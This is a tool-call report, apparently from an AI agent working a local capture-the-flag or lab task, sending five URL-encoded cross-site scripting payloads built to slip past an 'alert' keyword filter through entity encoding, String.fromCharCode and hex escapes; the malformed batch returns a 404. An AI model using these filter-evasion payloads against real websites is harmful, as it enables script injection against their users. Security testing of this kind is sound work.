# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: bypass_alert_filter_variants
- **Call ID**: 3KtImHAcA9s4nQlD91TCWreWvzi

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32863
concurrent: 1
delay-seconds: 0
https: "no"
max-body-size: 4096
method: GET
paths: \n/page?name=%3Csvg%20onload%3Dal%26%23101%3Bert%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3Dwindow%5B%27al%26%23101%3Bert%27%5D%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3Dwindow%5BString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%5D%28%27XSS%27%29%3E\n/page?name=%3Cimg%20src%3Dx%20onerror%3D%61ler%74%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3D%26%2397%3Bl%26%23101%3Brt%28%27XSS%27%29%3E\n
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 1, Delay: 0.00s, Timeout: 10s
[info] Starting sequential batch requests...
[info] [1/1] \n/page?name=%3Csvg%20onload%3Dal%26%23101%3Bert%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3Dwindow%5B%27al%26%23101%3Bert%27%5D%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3Dwindow%5BString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%5D%28%27XSS%27%29%3E\n/page?name=%3Cimg%20src%3Dx%20onerror%3D%61ler%74%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3D%26%2397%3Bl%26%23101%3Brt%28%27XSS%27%29%3E\n -> Status: 404, Size: 232 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2023463759.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/page?name=%3Csvg%20onload%3Dal%26%23101%3Bert%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3Dwindow%5B%27al%26%23101%3Bert%27%5D%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3Dwindow%5BString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%5D%28%27XSS%27%29%3E\n/page?name=%3Cimg%20src%3Dx%20onerror%3D%61ler%74%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3D%26%2397%3Bl%26%23101%3Brt%28%27XSS%27%29%3E\n
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 12 Dec 2026 00:43:14 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/page?name=%3Csvg%20onload%3Dal%26%23101%3B...   404      232       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
